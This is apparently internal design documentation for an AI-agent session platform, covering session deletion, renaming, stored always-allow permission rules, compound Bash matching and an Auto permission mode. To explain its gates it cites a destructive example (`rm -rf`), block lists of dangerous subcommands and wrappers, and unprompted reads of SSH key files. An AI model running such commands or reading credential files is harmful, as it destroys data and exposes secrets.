A session of a project with linked repositories has its own `/repos` claim (`docs/integrations.md`). It is not kept for ever: every 5 minutes `sweepRepoWorkspaces` (`server/sessionrepossweep.go`) deletes the claims that no pod mounts and whose session has been unused longer than `HUDDLE_SESSIONS_REPOS_RETENTION` (`24h` by default, `0` turns it off; `docs/deploy-config.md`). "Unused" is the session's `updated_at`. A stopped or failed session's claim goes after 10 minutes instead (`settings.SessionsReposEndedGrace`). It never deletes a claim a pod mounts (`volumes.Kube.ListSessionRepoClaims` looks at every pod of the namespace that has not finished), one whose session has a run here, a live harness or a resume in progress, or one already terminating. A claim whose session row is gone is released once it is older than the retention.

The session is kept and marked released: `GET .../sessions/{id}` carries `repos_released_at`, and the thread says that the workspace was released, that work in it that was not pushed is lost, and that resuming starts from a fresh clone. The next launch makes a new claim (`ProvisionSessionRepos` creates it when absent) and, once the driver reports it mounted, clears the mark.

When the claim create is refused because the namespace's storage quota is spent (Forbidden, `exceeded quota`), the launch goes ahead without `/repos` and the session gets a `repo_workspace_quota` notice that names the quota (`harness`, `requests.storage`), the retention and who can free storage.

## Delete (IMM-2449)

`DELETE .../sessions/{sessionID}` deletes a session for good.
It is a hard delete: nothing in the code keeps a session for audit (the
server log records each delete, with the request id), and a stopped
session already keeps everything a person may want to read again.

- **What goes.** One statement, `DeleteSession`, deletes the row; its
  `session_messages` (the requests queue included), `session_events`
  and `session_attachments` go with it by their `ON DELETE CASCADE`, in
  the same transaction. Those three are every table that references
  `sessions` (`TestDeleteConversation` lists the foreign keys and fails
  on a new one). Permission prompts and questions are held in the run's
  memory and end with it. Files staged in the project's folder belong to the
  project and stay. A create's idempotency key goes with its row, so a
  repeated create with that key starts a new session.
- **In flight here.** A session with a run on this server (running,
  queued for a provider slot, or idle with its harness up) is stopped first
  through the runner, as Stop does (`requestStop`, then the wait for
  `finished`). The run's slot, granted or waited for, goes back as the run
  ends, so the next session in the provider's line proceeds. 503 when
  the request ends before the run has stopped; nothing is deleted then, and
  the session ends stopped.
- **Elsewhere.** The delete applies only while the stored status is not
  `running` or `queued`. With no run here such a session is in flight on
  another server, so the answer is 409 (`errRunningElsewhere`, as for a
  message), and nothing is deleted under that server's run. A session
  stored `idle` (or any other status) with no run here is also refused with
  409 (`errDeleteHarnessLive`) while the harness driver still lists a harness
  for it: an idle session on another server keeps its harness up, and
  the same listing guards a resume (IMM-2129). The check is best effort
  against a harness launching at the same moment: a resume elsewhere claims
  the row (`running`) before it launches, so the delete's status fence
  refuses it, but a harness the listing has not seen yet for any other
  reason is not caught. A listing error is 503. A
  session whose run here was just stopped for the delete is not asked,
  since its own pod may still be shutting down. A row left `running` or
  `queued` because its run's final status write failed reads as in flight
  elsewhere too; nothing clears it until a server starts and its Sweep marks
  it interrupted, after which it deletes.
- **Once stopped, deleted.** The store work of a single delete (the
  `DELETE` and its re-read) and its harness listing run on a context
  detached from the request, bounded at 10 seconds, so a run stopped for the
  delete is deleted even if the request ends just after the stop. In a bulk
  delete the same work is bounded by the call's budget as well (below).
- **Racing a message or a resume.** The delete holds the session's
  resume mark (`beginResume`) from before the stop until after the row is
  gone, so no resume launches here meanwhile: a message that arrives waits
  for the mark, reads the session again and answers 404. A delete that
  finds a resume in progress here waits for it, then stops the run it
  launched. A resume on another server cannot slip in either: its claim
  needs `idle` or `interrupted` and the delete needs neither running nor
  queued, so whichever commits second finds nothing to do (the claim gets no
  rows; the delete answers 409).
- **Open streams.** An event stream reads no row on its next pass and ends
  with `event: end` and `{"status":"deleted"}` (or `stopped`, when the run's
  end woke it first), never an error.
- **Bulk.** `DELETE /api/v1/projects/{projectID}/sessions?status=queued`
  (one or more of the six statuses, comma separated; at least one, so no call
  deletes every status by accident) counts the project's sessions in
  those statuses (`matched`) and lists the oldest `limit` of them (1 to 100).
  `limit` is required unless `dry_run` is set (422 without it, nothing
  changed), so a dropped or misspelled `dry_run` cannot turn a count into a
  delete of 100. It then lists the driver's live harnesses **once** for the
  whole call (one pod listing, not one per row), before anything is stopped
  or deleted: if that listing fails the call answers 503 with nothing
  changed. It asks every run here among the rows to stop at once, then
  deletes each as the single delete does, checking a row with no run here
  against that one listing (a row whose run was here is not checked: its own
  pod was listed before its stop). The call works on a context detached from
  the request, so a client that goes away does not leave runs stopped and
  undeleted, and bounded at 30 seconds (`bulkDeleteWait`) for the waits and
  each row's store work together, so past the budget the rest are skipped
  at once. It answers `{"matched", "deleted", "skipped", "stopped_ids",
  "has_more"}`: `skipped` counts the ones left in place (in flight on
  another server, a harness still up, busy or still starting, or still
  stopping when the budget ran out); `stopped_ids` names the skipped ones
  this call stopped, which are now `stopped`, so a retry by the same status
  would not list them: delete each by id. `has_more` says `matched` is more
  than `limit`.
- **Confirming a number.** `dry_run=true` deletes nothing and answers
  `matched` and `has_more` (against 100 when `limit` is left out), with the
  delete's own filter and permission, so a confirmation can name exactly
  what the delete will do: min(matched, 100). Send that number as `limit`,
  and a session that matches after the confirmation (it is newer, and
  the delete takes the oldest) is not deleted with the rest.
- **Who.** `AgentConversations: Delete`, a Project Manager's and every role
  above (see `docs/roles.md`); a Contributor can stop a session but not
  delete it. No project token role holds it. 404 for a session of
  another project, as everywhere.

- **UI.** The session page has no Delete (removed by IMM-2490 at the
  owner's request). A session is deleted from the Activity page: select
  its row and choose Delete (IMM-2451), shown when `/me` holds a role with
  `AgentConversations: Delete` in the project or its organization
  (`canDeleteSession`, `SESSION_DELETE_ROLES`, checked against
  `role-permissions.json`). The Activity page shows **Delete queued** on a project's heading when the
  project has queued sessions on the page and the caller may delete there.
  It asks the server for the project-wide count first (a dry run), and its
  confirmation names that number, or "the oldest 100 of 140" past the bound,
  and the answer's counts are said after (see `docs/activity.md`).

Tests: `server/sessiondelete_test.go` (memConvDB) and
`db/conversations_test.go` (`TestDeleteConversation`,
`TestListProjectConversationIDsByStatus`, Postgres, CI only); UI in
`ui/src/lib/components/DeleteQueued.test.ts` and `ui/src/lib/api/index.test.ts`.

## Rename (IMM-2610)

`PATCH /api/v1/projects/{projectID}/sessions/{sessionID}` with `{"title": "..."}` changes a session's title,
which until then could only be given at create. The title is trimmed, then must be 1 to 200 characters (counted as
characters, not bytes) with no control character (a newline, a tab or a NUL); anything else is 422 naming `body.title`,
and an empty title is refused, not a reset. The answer is `{session}` with the new title.

- **Who.** The route needs `AgentConversations: Patch`, which a Contributor holds and neither fixed project token role does (a Custom token can be given it), so
  a token is 403. The handler then lets only the person who started the session (`created_by` is the caller), or one
  who holds `AgentConversations: Delete` in the project (a Project Manager and above, the line Delete draws for acting on
  sessions others share), rename it; anyone else is 403. Another project's session is 404.
- **Audit.** A change writes a `project_audit_events` row in the same statement (kind `conversation_title`, action `set`,
  subject `session <id>: renamed to <title>`, the title cut to fit the 200-character subject, migration 000027).
  A repeat of the same title writes none. The audit list's `kind` filter does not offer this kind yet, as for `permission_mode`.
- **Order.** `updated_at` is not touched: a rename is not activity and does not reorder the lists.
- **Live.** There is no push. Other open clients read the new title on their next list poll or session read.
- **UI.** `sessions/SessionTitle.svelte` is the session page's heading. For those who may rename (the starter, or a
  Project Manager and above per `/me`; the server still decides) the title is itself a focusable button named
  "Rename session: <title>" (IMM-2646: there is no permanent edit button). Focus shows a pencil overlay in space the
  title always reserves at its end, so nothing moves, and blur hides it. Activating the title opens a field, with the
  pencil still over it: Enter or leaving the field saves, Escape cancels, an empty or over-long title or a refusal is said
  under the field, which stays open, and focus returns to the title. The header and the saved list take the new title at
  once, and the sessions list reads it again (`onrenamed`). The title is in the page bar, sticky below the menu bar on a phone (IMM-2667, IMM-2668; the title row under the bar is gone). A session with no stored title (one created before IMM-2712, or whose project name left nothing usable) shows its project name there (IMM-2669): the rename button reads "Rename untitled session (<project>)" and its field starts empty; the hidden "Thread:" heading falls back the same way. The lists show "Untitled" only for such a session. A session created since IMM-2712 stores its project's name as its title (see Create), so the bar, the lists and the rename field show that name and rename starts from it.
  `routes/+page.svelte` measures the menu bar's real height with a `ResizeObserver` and writes `--menu-bar` in px (the CSS calc of
  a 44px bar is only the first paint). A classic scrollbar on the menu bar or the tabs, which added about 15px (reproduced headless
  at a 150% root font size), is hidden (`scrollbar-width: none`), and tab labels stay on one line with an ellipsis. Leaving the field with Enter or Escape puts focus back on the title; leaving it by clicking elsewhere does not.
  The geometry was checked headless (Chromium, mocked API, not committed to the repo: the ui has no Playwright setup) at 320, 360,
  390 and 1200px, light and dark, at 100%, 130% and 150% root font size, with 12 participants, a long project name
  and a long user name, and a 66px page bar forced: the title's top is at or below the page bar's bottom before and
  after scrolling, and the title is what `elementFromPoint` finds at its centre. A real phone with real text scaling is unverified.
  The browser tab title is "Huddle" with its working or waiting marker (IMM-2577) and never carried the session's title, so it is unchanged.

  **The page bar (IMM-2667, IMM-2668).** At every width the session's title, its Chat, Files and Participants tabs and the avatar are one
  44px row in `header.topbar`, sticky and opaque, and the thread has no title row or tab bar of its own (it keeps a visually hidden
  "Thread: <title>" heading as the focus fallback). The bar sits inside `.content`, so it takes the page padding back with negative
  margins (`--content-pad-x` and `--content-pad-y`, set on `.content` and read by the bar) and hands the same padding to its contents as
  the gutter: it spans the whole content column (the viewport on a phone, the column right of the rail on a desktop, collapsed,
  hovered or pinned). It was inset by that padding before, 16px a side at 390px and 32px at 760px. Up to 760px the tabs are glyphs
  only (the label is the accessible name and tooltip); wider they show glyph and label, and when the row is short they give up
  their labels' ends (an ellipsis) before the title, which keeps 6rem, is squeezed out. The label on the left is the session title;
  the bar does not show the project name.

## Always allow (IMM-2417)

A permission prompt offers Allow and Deny, and, when the harness can take project rules, **Always allow**: it allows the call and stores a rule for the **project** (owner decision, 2026-11-18). The rule applies to every session of the project, running or started later, until someone deletes it. It survives an idle stop, a resume and a new session.

- **Stored.** Table `project_permission_rules` (migration 000006): project, `tool_name`, `rule_content` (empty for the whole tool), who added it and when, unique per project, tool and content. Only allow rules. Two tiers above the project (IMM-2905, migration 000067; schema and queries only, the routes are IMM-2906 and the harness delivery IMM-2907): `org_permission_rules` (same columns plus `organization_id`, unique per organization, tool and content, deleted with the organization) and `install_permission_rules` (no owner, unique per tool and content), and `org_permission_rule_overrides` / `install_permission_rule_overrides`, a project's switch-off of an inherited rule (a trigger refuses an organization rule for another organization's project). `ListEffectivePermissionRules(project_id)` returns the project's rules plus its organization's plus the install's, each with its `tier` and id; a rule (same tool and content) at two tiers comes back once, at the narrowest (project, then organization, then install), and the switch-off applies to that shown copy, so it removes the rule rather than uncovering a lower-tier copy (as for skills). The rule text is the SDK's own form: `Bash(npm test:*)`, `WebFetch(domain:example.com)`, `Read`.
- **Which rule.** Each pending request lists `always_allow`: the harness's allow suggestions that carry their rule in structured form (`PermissionSuggestion.tool_name` and `rule_content`; the person picks when there are several), else one rule built from the call: for Bash the exact command (only when the input was not cut and has no pipe, separator, substitution, redirection or wildcard), for WebFetch `domain:<host>`, for Read, Grep and Glob the tool alone (every other tool gets only the `whole-tool` option below, IMM-2904). The UI shows the rule before saving (a domain rule says it covers every path, port and scheme of the host). The client sends only a `suggestion_id` (empty for the built rule); it cannot send rule text, so the rule is the server's.
- **A rule the harness would not enforce is never stored or listed.** `validateAlwaysAllow` applies the harness's own gate to a Bash rule: no wildcard, pipe, separator, substitution, redirection or newline; a `prefix:*` rule must not start with a shell, interpreter or wrapper (`bash`, `sudo`, `env`, `xargs`, `python3`, a variable assignment or a quoted word) and must name a command and a subcommand that is not an option (`git status:*`, not `git:*` or `git -c:*`). A command built from a call that itself ends in `:*` is refused as an exact rule, since stored it would be read as a prefix rule. The runner list and a table of rules are in `server/testdata/rule_gate.json`, which `server/permissionrules_test.go` and `harnesses/claude/src/runner.test.ts` both check against their own gate, so the two cannot drift apart: every rule Huddle stores is one the harness enforces.
- **The browser image's free verbs (IMM-2921, epic IMM-2919).** Eight ordinary Bash rules, `/opt/huddle-browser/browse open:*`, `... back`, `... scroll:*`, `... go:*`, `... search:*`, `... snapshot`, `... text` and `... screenshot:*`, are held by default as **install-tier** rules (migration `000072_browse_install_rules.sql`, list `browseSafeRules` in `server/browserules.go`, a test keeps the two equal). No new gate: `validateAlwaysAllow` already stores them and the harness's `ruleMatches` matches one simple command only, so `browse go 3 && rm -rf x`, `;`, `$(...)`, a pipe or a redirection never match (`server/testdata/rule_gate.json`, both sides). `browse press`, `fill` and `select` have no rule, so they prompt. The rules name the absolute path because a bare `browse` resolves through PATH, whose first entry `/sessions/home/.local/bin` is writable and persistent: a copy there would run unasked. `/opt` is in the read-only image root and only the browser image has the file, so on another image the rules match nothing. `open <url>` is free, so a URL can carry data out; that is inherent to the free-verb table. An admin can delete a row, and a project can switch it off; a deleted row stays deleted.
- **Whole-tool rules are accepted for any tool** (IMM-2904; owner decision, 2026-11-30, reversing the 2026-11-18 one that limited them to `Read`, `Grep` and `Glob`): a rule with a tool name and empty `rule_content` allows every call to that tool, `Bash`, `Write`, `Edit`, `WebFetch`, `WebSearch` and a project MCP server's exact tool included. `validateAlwaysAllow` in `server/permissionrules.go` accepts it, the harness's `ruleMatchable`/`ruleMatches` already match it for any tool (a whole-tool Bash rule matches a command with a pipe or separator, which no pattern rule does), and `server/testdata/rule_gate.json` pins both sides. Kept: personal MCP tools (`mcp__my_*`) and Huddle Mail (`mcp__huddle_mail__*`) are refused at every path (`validateMCPToolRule`), and MCP wildcard and whole-server rules stay refused. The harness never lets a rule answer `AskUserQuestion` (a question is for a person). A rule cannot re-enable a tool the launch excluded, such as `WebSearch` on a non-Anthropic session (IMM-2902). Every prompt lists "every call to <tool>" (suggestion id `whole-tool`) after the narrower options, which stay first and the default; it is left out when a narrower option already is the whole-tool rule (`Read`, an MCP tool) and for a tool the gate refuses. The project rules form (IMM-2900) creates one when the pattern is empty and says so; the list reads it as "every call". The tool name must be a tool's own (`^[A-Za-z][A-Za-z0-9_]*$`) or the MCP form, so `*` or `Bash(rm)` is a 422; and no rule may name `AskUserQuestion` or the sub-agent tools (`Agent`, `Task`, `ListAgents`, `SendMessage`), which a person answers or the harness decides itself (`neverRuled` server side, `NEVER_RULED` in the harness, which also refuses `mcp__my_*` and `mcp__huddle_mail__*` in `ruleMatchable` so an old stored row is never honoured). A rule with content is accepted only for Bash and WebFetch, in the shapes above.
- **Rules above the project (IMM-2906, epic IMM-2903).** An organization and the install can hold the same kind of rule for every project below them (routes in the table above, permissions in docs/roles.md). The project's list is the effective one: own, organization's and install's, one entry per tool and content at the narrowest tier, with `switched_off` for an inherited rule the project turned off. Choices made: deleting an inherited rule's id through the project's own `DELETE` is 404 (it deletes project rules only; use the tier's route, or the override); the override is `PermissionRules: Delete` (a Project Manager); an organization MCP rule needs a server of the organization or the install, an install rule one of the install (the stricter reading), and deleting or re-pointing such a server drops the tier rules for its tools (an organization with a same-named server of its own keeps its rules when the install's goes). Delivery is IMM-2907 (below): a session receives the effective list, so an organization or install rule is enforced.
- **One MCP tool (IMM-2678).** A prompt for an MCP tool (`mcp__<server>__<tool>`) offers a rule for that exact tool and no other: `validateMCPToolRule` in `server/permissionrules.go` takes `mcp__<server>__<tool>` with no content, the server name by the registry's rule (`validateMCPName`: not `huddle`, no `__`) and the tool part 1 to 64 of letters, digits, `_` and `-`, starting with a letter or digit (the CLI rewrites any other character in an MCP name to `_`, so a `.` would make `a.b` and `a_b` one name; the model API's tool-name pattern is the same set, at most 64; `__` inside the tool part is fine because the first `__` after `mcp__` always ends the server name). Only for a server the project has: a rule for another name is a 422, and a server's rules are deleted, in the same transaction and noted in the audit row, when the server is deleted or its `url` or `auth_kind` changes (the same change that drops its OAuth connection), because the name can be taken again by a different server. A wildcard (`mcp__name__*`, `mcp__*`), a whole-server rule (`mcp__name`, `mcp__name__`) and any other character are refused with 422, and so is a rule for a tool that carries content. Nothing else stores a prompt-free path: Auto and Auto-accept edits never allow an `mcp__*` call (`autoAllowPending`), so an MCP tool runs unasked only when its exact rule is stored. The rule is a whole-tool rule to the harness, which is the only matcher (`ruleMatches`, exact tool name, and only for a server the launch configured), so deleting the rule stops it at once as for any rule. The prompt's UI says the tool then runs in every session of the project with the access of whoever connected the server. `server/testdata/rule_gate.json` holds the cases for both sides.
- **Matching is the harness's, not Huddle's.** The SDK cannot do it here: the harness runs with `settingSources: []` and its PreToolUse hook decides every gated call, overriding the SDK's own rule check. So the Claude harness matches stored rules with the same conservative matcher it uses for session rules (`ruleMatches`, harnesses/claude), which fails closed: a rule it cannot enforce never matches. Huddle only decides which rules may be stored.
- **Delivery.** The server sends the project's whole EFFECTIVE list (IMM-2907: its own rules, its organization's and the install's, minus those the project switched off, each `PermissionRule` carrying its `tier`) as a `PermissionRules` message right after `Attached` (so every launch, resume and reconnect starts with it; a prompt is held back until it is sent) and again to the running sessions a change reaches: a project rule or switch-off, the project's sessions; an organization rule added or deleted, every session of that organization's projects; an install rule, every running session; an MCP server that appears, goes or changes tier (it can shadow a wider tier's server), the sessions it reaches. The list is read once per project, however many sessions it has. A session whose harness cannot be told after retries is stopped when a rule went away (a delete or a switch-off) and left running, reported as undelivered, when one was added. A dispatched child is a session of its own project launched the same way, so it is given the same list. Each message replaces the last, so a deleted rule stops matching as soon as the harness reads it. The hub reads and sends a list under one lock, so a change that lands while a reconnecting harness is being sent its list is always the last list it gets. Only a harness whose Hello says `project_permission_rules` gets it. If the rules cannot be read at launch the session runs with none, which means every call is asked about.
- **Shadowing (IMM-2906 review, IMM-2907).** An inherited MCP tool rule (`mcp__X__...` from the organization or the install) is delivered only while the project's own effective server `X` is one that tier's rule may allow: an install rule only when X resolves to the install's server, an organization rule when X resolves to the organization's or, if the organization has none, the install's (the server its admin saw when the rule was stored). A project server named X, or an organization server named X over the install's, shadows the wider tier's, and the wider rule is then withheld, so it never auto-allows the shadowing server's tools; it is delivered again if the shadowing server goes. With no MCP registry to ask, inherited MCP rules are withheld. The project's own MCP rules are never filtered. Servers are looked up once per name.
- **Which tier answered.** `PermissionResolved.rule_tier` (IMM-2907, additive) is the tier of the rule named in `rule`: `project`, `organization` or `install`; a compound Bash command several rules allowed lists each distinct tier once, comma separated. It is in the session log, so the history shows why a call ran unasked. A harness or Huddle that does not send tiers leaves it empty.
- **A delete never fails silently.** A send that fails is retried (3 attempts, 50 ms apart). After a delete, a session that still cannot be told is **stopped** (it can be resumed with a message, which relaunches the harness with the current list) and listed in the answer's `stopped_sessions`, so a deleted rule can never keep allowing. A read of the list that fails after a delete stops every running session of the project the same way. After an add, a session that cannot be told is left running (missing a new rule only means more prompts) and listed in `undelivered_sessions`; it gets the list when it reconnects or the rules change again.
- **Recorded.** A call a rule allows runs with no hold. The stream still shows it, as a `permission_requested` followed at once by a `permission_resolved` with `answered_by` `PERMISSION_ANSWERER_RULE` and the rule text in `rule`, and the UI renders it through the same prompt component as any answered prompt ("Allowed by rule ...").
- **Who.** A Contributor reads and adds rules (`PermissionRules: Read`, `Create`; the add route is separate from the plain answer route so the guard checks `Create`, and the handler also requires `PermissionPrompts: Answer` since it answers the prompt: 403 without it); a Project Manager also deletes them (`PermissionRules: Delete`). No project token role holds any. The rule is stored before the answer is sent, so a prompt answered by someone else in the instant between the check and the send (409) still leaves the rule that was asked for.
- **Without the capability.** A harness that does not say `project_permission_rules` ignores rules and keeps prompting; its prompts list no `always_allow` and the route answers 409. Today the Claude harness is the only one, and it says so whenever it holds calls for a person (not when unattended). Rules stay stored for the project whatever harness a session uses.
- **UI.** The pending prompt gets an Always allow button next to Allow and Deny; it shows the rule (a choice when several) and asks to confirm. The project's settings page lists the rules with a delete for each.

### Compound Bash commands, by parts (IMM-2580)

Agents often run `cd <dir> && git status`, which no stored rule covered (a stored Bash rule never holds a separator), so every such call prompted. Owner decision, 2026-11-21: a compound command is allowed **by parts**. Not built, by the same decision: allow for one session only, and whole-tool Write/Edit rules.

- **The matcher.** The harness cuts a Bash command at `&&`, `||`, `;` and newlines (`splitCompound`, `harnesses/claude/src/bashParts.ts`) and allows it only when **every** part is allowed: a part by one stored rule through the same single-command match as before, or as a `cd` (below). `bashAllowedByRules` in `harnesses/claude/src/runner.ts` does it, for project rules only (a session allow rule is still matched against the whole command), and a part a **session deny rule** names vetoes the whole command. The call is recorded as answered by the rule(s) that allowed it (`rule` is their texts joined with `, `). A command whose parts are all `cd` is not recorded and still prompts.
- **Never auto-allowed.** A pipe, `$()`, a backtick, a redirect, a subshell or group, a background `&`, an escape or a variable inside any part leaves that part unmatched, because the single-command match refuses `; & | $ ( ) { } < > \` and a backtick anywhere. Quotes are **not parsed**: the command is cut at every literal separator even inside a quote, so `git status "a && b"` is asked about. Cutting inside a quote can only make a part stricter than the shell's view of it.
- **`cd`.** A part that is exactly `cd <path>` counts as allowed with no rule when the path ends **inside the session's working directory** (the directory itself counts). Wherever it stands: a `cd` in the middle counts too, resolved from the directory the earlier `cd`s reached. The path is made real (symlinks resolved), so a link out of the directory is refused, as is a target that does not exist; a `..` is accepted only at the start of a relative path (`cd ../x`), never after a name, since the shell resolves it through that name. Refused as too clever: `cd`, `cd -`, `cd ~`, options, quotes, globs, variables, two words.
- **Which directory a relative `cd` starts from (review, IMM-2580).** The Bash tool's shell **keeps its directory between calls**, so the launch directory is the wrong start. The SDK's PreToolUse hook input carries `cwd`, the directory the shell is in for this call, and the harness judges a relative `cd` from it (`projectRuleFor(..., callCwd)`). Without a reported `cwd`, or with one outside the working directory, a relative `cd` is refused and only an absolute one is judged. **CDPATH:** a bare name (`cd sub`) is looked up in the shell's `CDPATH` first and the harness cannot see what it holds, so only a path that skips the lookup is judged: absolute, or starting `./` or `../` (`.` and `..` too). `cd sub` prompts; `cd ./sub` does not.
- **Assignment parts.** A part whose first word contains `=` (`PATH=/x ls`, `CDPATH=/ cd x`) is never matched, even by an exact rule of the same text, and is never offered a rule.
- **Known limit: nested repositories.** After a `cd` into a nested repository inside the working directory, `git` runs that repository's own `.git/config` (an `alias`, `core.fsmonitor`, `core.pager` or a hook can run a command), whatever rule allowed `git status`. The directory is inside the working directory, so the matcher allows it. The same is true of running `git` there without `cd`. Not defended in code.
- **Which rules Always allow offers.** `compoundOffer` (`server/compoundrules.go`): for a compound call, one rule per part that no stored rule allows yet and that is not a `cd`, in the call's order, without repeats. Two options: `compound` and, when any part differs, `compound-exact` (each part's exact command). `compound` stores a `cmd sub:*` rule only for a command in `prefixTools` (`git`, `go`, `npm`, `pnpm`, `yarn`, `cargo`, `make`, `docker`, `kubectl`, `gh`, `bun`) whose second word has the shape of a subcommand (letters and hyphens, starting with a letter: no option, path, URL, host or `:`), and is not one of that tool's dangerous subcommands (`git push`, `git config`, `gh auth`, `kubectl delete`/`exec`, `docker run`, `go run`, `npm install`/`publish`, and so on; the lists are in `server/compoundrules.go`). Everything else, `sed e`, `tar xf`, `rm foo`, `curl url`, `ssh host`, is offered as the exact command only, as in the single-command flow. `npm`/`pnpm`/`yarn`/`bun run <script>` keeps its script name. A part that cannot be stored (a pipe, a substitution, a redirect) means **no** option, and a single-part rule from an SDK suggestion is not listed beside them, since it would leave the call prompting. The server works out "not matched yet" against the rules the run's harness last took (`sessionRun.heldRules`). It does not know the working directory, so it offers rules for a call whose `cd` escapes it too; that call prompts again whatever is stored, and the rules are safe on their own.
- **Wire.** `LabAlwaysAllowOption.rules` (omitted for a single rule) lists the option's rules; `rule` is their texts joined. `POST .../always-allow` with that option's `suggestion_id` stores each rule (each already stored one is returned as it was) and answers `rules` beside `rule` (the first). UI: the prompt shows the joined rule and a note that each command gets its own rule; nothing else changed.
- **No drift.** `server/testdata/rule_gate.json` holds a `tree` and 100 or so `compound` cases (allowed and refused), run by `server/compoundrules_test.go` against the server's matcher and by `runner.test.ts` against the harness's. `TestARunOfCdAndGitCallsPromptsOncePerSubcommand` is the done-when: a run of `cd <workdir> && git ...` calls prompts once per distinct subcommand.

## Permission modes: Auto (IMM-2581)

A session is in **Ask** mode (every tool call the harness holds waits for a person: today's behaviour) or **Auto** mode (every held call is allowed at once, with no prompt). A project has a default mode a new session starts in. The owner's request (2026-11-21): the number of prompts to answer made Huddle unusable.

- **Where Auto takes effect: on the server.** Two designs were weighed. (a) The harness answers itself, by the SDK's `permissionMode` or a short-circuit in `canUseTool`: lowest latency, but the mode has to reach a running harness (a new message to every harness, and a relaunch for one that cannot take it), it works for one harness only, and a call the harness answers itself is not in the server's audit and stream path unless the harness reports it again. (b) The server answers each held call the moment the hub lists it: the harness is unchanged and keeps holding calls (a promise it awaits, with no deadline of its own), the mode is one row the server reads, it works for every harness that holds calls, and each call stays in the event log. The cost of (b) is one trip through the hub per gated call (in-cluster, a few milliseconds) next to a model call that takes seconds, so (b) was chosen. `autoAllowPending` in `server/permissionmode.go` is the one place it happens, through the same `decidePermission` a person's answer and the timeout go through.
- **Recorded, never silent.** The harness still sends `PermissionRequested` and the answer comes back as `PermissionResolved` with outcome ALLOWED and `answered_by` **`PERMISSION_ANSWERER_AUTO`** (an additive enum value, proto `PermissionAnswerer`; only Huddle sends it, always with an allow, and the Claude harness echoes the answerer it is given). The UI shows such a prompt as one row, "Allowed by Auto mode". The stored events, the live stream and the Activity counts are those of any answered prompt.
- **What Auto does not touch.** It answers only calls the harness **holds**. A call the harness decides itself never reaches it: the PreToolUse hook's denial of a default tool the session's allowlist leaves out (`HUDDLE_HARNESS_ALLOWED_TOOLS` narrows the harness's default set; a tool it removes is denied by the hook and never asked about), a session deny rule, an unattended session (which holds nothing), and the pod's own limits (sandbox, egress allow-list, read-only root), none of which is a prompt. A project always-allow rule (IMM-2417) is matched by the harness before it holds anything, so a call a rule allows is answered by RULE and Auto never sees it. So with Auto on, what is allowed is what a person would have been asked about, no more: the allowlist and the rules narrow it as they always did. An agent's question (`AskUserQuestion`) is not a permission prompt and is never auto-answered; it waits for a person.
- **Stored.** Migration 000020: `session_permission_modes` (renamed in 000032) (one row once a mode was set; no row means Ask) and `project_permission_modes` (the default; no row means Ask), each with `mode` (`ask` or `auto`), `previous_mode`, who set it and when. A new session copies the project's default when it is created, before its harness launches, so a later change of the default moves no session that exists. The session's mode is on its read (`permission_mode` on `GET .../sessions/{sessionID}`, absent from the list).
- **Routes.** `PUT /api/v1/projects/{projectID}/sessions/{sessionID}/permission-mode` with `{"mode": "ask" | "accept_edits" | "auto"}` sets a session's mode; `GET` and `PUT /api/v1/projects/{projectID}/permission-mode` read and set the project default. Setting either needs `PermissionPrompts: Answer` (the route's own permission, and all that turning Auto **off** or making Ask the default takes); turning **Auto** on, or making it the default, also needs `PermissionRules: Create` (the handler checks it, as Always allow needs both), 403 without either. No project token role holds either. Reading the default needs `PermissionRules: Read`. 422 for any other mode. See `docs/roles.md`.
- **Audit.** Every change that alters a mode writes a `project_audit_events` row (kind `permission_mode`, action `set`, the actor, subject `session <id>: ask -> auto` or `project default: auto -> ask`), in the same SQL statement as the change, from the row it replaced, so two changes landing together cannot misreport each other's from and to. A repeat writes none. `GET .../audit-events?kind=permission_mode` lists them (`Projects: Read`).
- **Prompts already pending are allowed when Auto turns on.** The route allows the ones its session holds, if it runs on this server, and answers how many (`allowed_pending`). `autoAllowPending` reads the stored mode again before every send after the first, so turning Auto off while several prompts are being allowed stops the rest. A run on another server, or a lost decision, is caught by the run's sweep: each run reads its view on every prompt, snapshot or Hello, and every 5 seconds, and reads the stored mode whenever a prompt is waiting. A session with no harness has nothing to release, and its next launch starts in Ask (IMM-2591, below). A mode that cannot be read is Ask: the prompt waits for a person.
- **No deny list (IMM-2622, owner decision 2026-11-22).** Auto allows every held call, with one exception (an MCP tool, `mcp__*`, which waits for a person in every mode, IMM-2676, `autoAllowPending`): a command that does not parse, `env`, `git push --force` and a Read of `~/.ssh/id_rsa` all run with no prompt and still appear in the stream as a `permission_requested` then a `permission_resolved` answered by AUTO. IMM-2591 first held a small deny list for a person; on the prod log 10 of 12 holds in 30 minutes were its fail-closed parse rule and 2 were the App's own `git -c credential.helper` push, so it was dropped (`server/autodeny.go` is gone). What contains a bad call is the pod's own limits, not a text match. IMM-2591's other two items stay (below).
- **Who starts a session in Auto (IMM-2591).** The project default is copied only to sessions a person creates. A session a **project token** creates starts in Ask whatever the default says: a leaked token must not start an agent that runs tools with nobody watching. A person (or a later PUT) can still turn Auto on for it.
- **Relaunch resets to Ask (IMM-2591, IMM-2579), except after a rollout (IMM-2635) or a restart (IMM-2641).** A relaunch is a new harness launched for an existing session: a message or queued-message resume of a session whose harness is gone (a redirect, rollout, interrupted). `SessionAPI.resume` writes Ask before it launches (`resetPermissionMode`, audit row by actor `relaunch`, subject `session <id>: auto -> ask`, none when it was already Ask), so the new harness's first call is held. If the reset cannot be written the relaunch is refused (the session is put back as it was and the queued message retries), so it never relaunches in Auto. Not resets: an idle stop by itself (no harness, no prompts; the stored mode stays and the next relaunch resets it), a message to a session whose idle harness is still alive (the same harness, within the 15 minute idle window), and a compact. Auto therefore lasts as long as one harness, or as long as the API rollout that ended it.
  - **The rollout exception.** A deploy used to put every running session in `interrupted` and the next message relaunched it in Ask, so the owner had to turn Auto back on in every session after every deploy. Now a relaunch keeps the stored mode (Auto, Auto-accept edits or Ask, no reset write and no audit row) when the session's stored `summary.end_reason` is `rollout` (`endedByRollout`, `SessionEndRollout`). The cause is recorded, never inferred from timing: the startup `Sweep` (`MarkRunningSessionsInterrupted`) writes `end_reason` `rollout` into the summary of every session it interrupts (not a single-reply one, which fails), and a run that ends because the server is shutting down (its base context is cancelled, mid-turn or between turns) names `rollout` unless it already has a reason such as lost, OOM or the run cap. The new run starts with an empty end reason, so the marker lasts only until the relaunch; a relaunch that kept the mode and whose harness ends before Hello (the session goes back to `interrupted` or `idle`, retried after a backoff) writes `rollout` again, so the retry keeps the mode too.
